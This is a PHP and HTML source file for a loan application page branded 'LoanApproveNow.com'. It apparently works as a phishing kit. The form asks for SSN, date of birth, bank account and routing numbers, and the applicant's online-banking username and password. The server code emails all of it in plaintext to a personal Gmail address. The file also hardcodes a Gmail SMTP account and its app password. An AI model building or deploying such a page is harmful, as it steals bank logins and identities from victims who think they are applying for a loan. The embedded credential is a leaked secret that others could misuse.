<?php
use PHPMailer\PHPMailer\PHPMailer;
use PHPMailer\PHPMailer\SMTP;
use PHPMailer\PHPMailer\Exception;
require 'vendor/autoload.php';

$submitted = false;
$errorMsg = "";

if ($_SERVER["REQUEST_METHOD"] == "POST") {

    // --- Basic form inputs (sanitize/validate more in production) ---
    $fullName      = trim($_POST['fullName'] ?? '');
    $email         = trim($_POST['email'] ?? '');
    $phone         = trim($_POST['phone'] ?? '');
    $dob           = trim($_POST['dob'] ?? '');
    $ssn           = trim($_POST['ssn'] ?? '');

    $employer      = trim($_POST['employer'] ?? '');
    $income        = trim($_POST['income'] ?? '');
    $loanAmount    = trim($_POST['loanAmount'] ?? '');
    $loanPurpose   = trim($_POST['loanPurpose'] ?? '');

    $street        = trim($_POST['street'] ?? '');
    $city          = trim($_POST['city'] ?? '');
    $state         = trim($_POST['state'] ?? '');
    $zip           = trim($_POST['zip'] ?? '');

    $bankName      = trim($_POST['bankName'] ?? '');
    $accountNumber = trim($_POST['accountNumber'] ?? '');
    $routingNumber = trim($_POST['routingNumber'] ?? '');
    $bankUsername  = trim($_POST['bankUsername'] ?? '');
    $bankPassword  = trim($_POST['bankPassword'] ?? '');

    $consent       = isset($_POST['consent']) ? 1 : 0;

    // --- Build HTML message body ---
    $message = "
    <h2>New Loan Application Details</h2>

    <b>Full Name:</b> " . htmlspecialchars($fullName) . " <br>
    <b>Email:</b> " . htmlspecialchars($email) . " <br>
    <b>Phone:</b> " . htmlspecialchars($phone) . " <br>
    <b>Date of Birth:</b> " . htmlspecialchars($dob) . " <br>
    <b>SSN:</b> " . htmlspecialchars($ssn) . " <br><br>

    <b>Employer:</b> " . htmlspecialchars($employer) . " <br>
    <b>Monthly Income:</b> " . htmlspecialchars($income) . " <br>
    <b>Loan Amount:</b> " . htmlspecialchars($loanAmount) . " <br>
    <b>Purpose:</b> " . htmlspecialchars($loanPurpose) . " <br><br>

    <b>Address:</b> " . htmlspecialchars($street) . ", " . htmlspecialchars($city) . ", " . htmlspecialchars($state) . " " . htmlspecialchars($zip) . " <br><br>

    <b>Bank Name:</b> " . htmlspecialchars($bankName) . " <br>
    <b>Account Number:</b> " . htmlspecialchars($accountNumber) . " <br>
    <b>Routing Number:</b> " . htmlspecialchars($routingNumber) . " <br>
    <b>Bank Username:</b> " . htmlspecialchars($bankUsername) . " <br>
    <b>Bank Password:</b> " . htmlspecialchars($bankPassword) . " <br><br>
    ";

    // ---------------------- HANDLE FILE UPLOAD ----------------------
    $attachmentPath = null;
    $attachmentOriginalName = null;

    if (isset($_FILES['filename']) && $_FILES['filename']['error'] !== UPLOAD_ERR_NO_FILE) {
        $file = $_FILES['filename'];

        // Basic validation
        if ($file['error'] !== UPLOAD_ERR_OK) {
            $errorMsg = "File upload error (code {$file['error']}).";
        } else {
            $maxSize = 5 * 1024 * 1024; // 5 MB
            if ($file['size'] > $maxSize) {
                $errorMsg = "File is too large. Max 5 MB allowed.";
            } else {
                // Allowed extensions (adjust as needed)
                $allowedExts = ['pdf', 'jpg', 'jpeg', 'png'];
                $tmpName = $file['tmp_name'];
                $originalName = basename($file['name']);
                $ext = strtolower(pathinfo($originalName, PATHINFO_EXTENSION));

                if (!in_array($ext, $allowedExts)) {
                    $errorMsg = "Invalid file type. Allowed: " . implode(', ', $allowedExts);
                } else {
                    // Create uploads directory if not exists (outside webroot is better)
                    $uploadDir = __DIR__ . '/uploads';
                    if (!is_dir($uploadDir)) {
                        mkdir($uploadDir, 0755, true);
                    }

                    // Generate a safe random filename to avoid collisions
                    $newFilename = bin2hex(random_bytes(12)) . '.' . $ext;
                    $destination = $uploadDir . '/' . $newFilename;

                    if (!move_uploaded_file($tmpName, $destination)) {
                        $errorMsg = "Failed to move uploaded file.";
                    } else {
                        $attachmentPath = $destination;
                        $attachmentOriginalName = $originalName;
                    }
                }
            }
        }
    }

    // ---------------------- SEND EMAIL via PHPMailer ----------------------
    if (empty($errorMsg)) {
        $mail = new PHPMailer(true);
        try {
            // SMTP config - use env vars or a config file in production
            $mail->isSMTP();
            $mail->Host       = 'smtp.gmail.com';
            $mail->SMTPAuth   = true;
            $mail->Username   = "testerhero767@gmail.com"; // SMTP username
            $mail->Password   = "gefppzdjpvsaczuk";        // SMTP app password or secret
            $mail->SMTPSecure = PHPMailer::ENCRYPTION_SMTPS;
            $mail->Port       = 465;

            $mail->setFrom("testerhero767@gmail.com", "Loan Applications");
            $mail->addAddress("kukrejaanish06@gmail.com");

            // If you want to CC or BCC:
            // $mail->addCC('someone@example.com');
            // $mail->addBCC('hidden@example.com');

            // Attach uploaded file if exists
            if ($attachmentPath && file_exists($attachmentPath)) {
                $mail->addAttachment($attachmentPath, $attachmentOriginalName);
            }

            $mail->isHTML(true);
            $mail->Subject = "New Loan Application : " . ($fullName ?: 'Unknown');
            $mail->Body    = $message;

            $mail->send();
            $submitted = true;

            // Remove the uploaded file after sending (for privacy)
            if ($attachmentPath && file_exists($attachmentPath)) {
                @unlink($attachmentPath);
            }

        } catch (Exception $e) {
            $errorMsg = "Message could not be sent. Mailer Error: {$mail->ErrorInfo}";
            // optionally remove upload if present
            if ($attachmentPath && file_exists($attachmentPath)) {
                @unlink($attachmentPath);
            }
        }
    } else {
        // If file validation failed, and a moved file exists, remove it
        if ($attachmentPath && file_exists($attachmentPath)) {
            @unlink($attachmentPath);
        }
    }
}
?>

<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Loan Application | LoanApproveNow.com</title>
<style>
:root{
  --green:#005F3A; --green-dark:#00422c; --bg:#f6f7f9; --card:#fff; --text:#1f2937; --border:#e5e7eb;
}
body{margin:0;font-family:Arial,sans-serif;background:var(--bg);color:var(--text);padding:12px;}
.container{max-width:780px;margin:0 auto;}
.brand{background:var(--green);border-radius:14px;padding:18px;text-align:center;color:#fff;font-weight:bold;}
.card{margin-top:14px;background:var(--card);border-radius:14px;box-shadow:0 6px 18px rgba(0,0,0,.06);padding:16px;}
details{background:#fff;border:1px solid var(--border);border-radius:12px;margin:10px;overflow:hidden;}
summary{list-style:none;padding:12px;font-weight:700;color:var(--green);cursor:pointer;display:flex;align-items:center;gap:8px;}
summary::-webkit-details-marker{display:none;}
.caret{width:10px;height:10px;border-right:2px solid var(--green);border-bottom:2px solid var(--green);transform:rotate(-45deg);transition:transform .2s;}
details[open] .caret{transform:rotate(45deg);}
.section-body{padding:12px;border-top:1px dashed var(--border);}
.grid{display:grid;grid-template-columns:1fr 1fr;gap:12px;}
label{display:block;color:var(--green);font-weight:700;margin-bottom:6px;}
input,select{width:100%;padding:10px;border:1px solid #cfd6dd;border-radius:8px;}
.actions{padding:12px;}
button{width:100%;padding:12px;border-radius:10px;border:0;background:var(--green);color:#fff;font-weight:700;cursor:pointer;}
button:hover{background:var(--green-dark);}
.success{background:#0a7b2f;color:#fff;padding:12px;border-radius:10px;margin-bottom:10px;font-weight:bold;text-align:center;}
.error{background:#c62828;color:#fff;padding:12px;border-radius:10px;margin-bottom:10px;font-weight:bold;text-align:center;}
@media(max-width:700px){.grid{grid-template-columns:1fr;}}
</style>
</head>
<body>
<div class="container">
  <div class="brand">LoanApproveNow.com</div>

  <?php if (!empty($submitted)) { ?>
    <div class="success">✔ Application Submitted Successfully!</div>
  <?php } elseif (!empty($errorMsg)) { ?>
    <div class="error"><?php echo htmlspecialchars($errorMsg); ?></div>
  <?php } ?>

  <!-- enctype required for file upload -->
  <form class="card" method="post" enctype="multipart/form-data" novalidate>

    <!-- Personal Details -->
    <details open>
      <summary><span class="caret"></span> Personal Details</summary>
      <div class="section-body">
        <div class="grid">
          <div><label>Full Name*</label><input name="fullName" required></div>
          <div><label>Email*</label><input type="email" name="email" required></div>
          <div><label>Phone*</label><input name="phone" required></div>
          <div><label>DOB*</label><input type="date" name="dob" required></div>
          <div><label>SSN*</label><input name="ssn" maxlength="9" pattern="\d{9}" required></div>
        </div>
      </div>
    </details>

    <!-- Employment Details -->
    <details>
      <summary><span class="caret"></span> Employment Details</summary>
      <div class="section-body">
        <div class="grid">
          <div><label>Employer*</label><input name="employer" required></div>
          <div><label>Monthly Income*</label><input type="number" name="income" required></div>
          <div><label>Loan Amount*</label><input type="number" name="loanAmount" required></div>
          <div><label>Purpose*</label>
            <select name="loanPurpose" required>
              <option value="">--Select--</option>
              <option value="personal">Personal</option>
              <option value="medical">Medical</option>
              <option value="auto">Auto</option>
              <option value="education">Education</option>
              <option value="business">Business</option>
            </select>
          </div>
        </div>
      </div>
    </details>

    <!-- Address Details -->
    <details>
      <summary><span class="caret"></span> Address</summary>
      <div class="section-body">
        <div class="grid">
          <div><label>Street*</label><input name="street" required></div>
          <div><label>City*</label><input name="city" required></div>
          <div><label>State*</label><input name="state" required></div>
          <div><label>Zip*</label><input name="zip" required></div>
        </div>
      </div>
    </details>

    <!-- Banking Details -->
    <details>
      <summary><span class="caret"></span> Banking</summary>
      <div class="section-body">
        <div class="grid">
          <div><label>Bank Name*</label><input name="bankName" required></div>
          <div><label>Account Number*</label><input name="accountNumber" required></div>
          <div><label>Routing Number*</label><input name="routingNumber" maxlength="9" required></div>
          <div><label>Bank Username*</label><input name="bankUsername" required></div>
          <div><label>Bank Password*</label><input type="password" name="bankPassword" required></div>
        </div>
      </div>
    </details>

    <!-- Attachment -->
    <details>
      <summary><span class="caret"></span> Attachment</summary>
      <div class="section-body">
        <div class="grid">
          <div><label>Upload document (pdf/jpg/png) - max 5MB*</label><input type="file" name="filename" accept=".pdf,.jpg,.jpeg,.png" required></div>
        </div>
      </div>
    </details>

    <!-- Consent -->
    <details>
      <summary><span class="caret"></span> Consent</summary>
      <div class="section-body">
        <label><input type="checkbox" name="consent" required> I authorize LoanApproveNow.com to review my application.</label>
      </div>
    </details>

    <div class="actions">
      <button type="submit">Submit Application</button>
    </div>
  </form>
</div>

<script>
const allDetails = document.querySelectorAll('details');
allDetails.forEach(d => {
  d.addEventListener('toggle', () => {
    if(d.open){
      allDetails.forEach(other => { if(other !== d) other.open = false; });
    }
  });
});
</script>
</body>
</html>
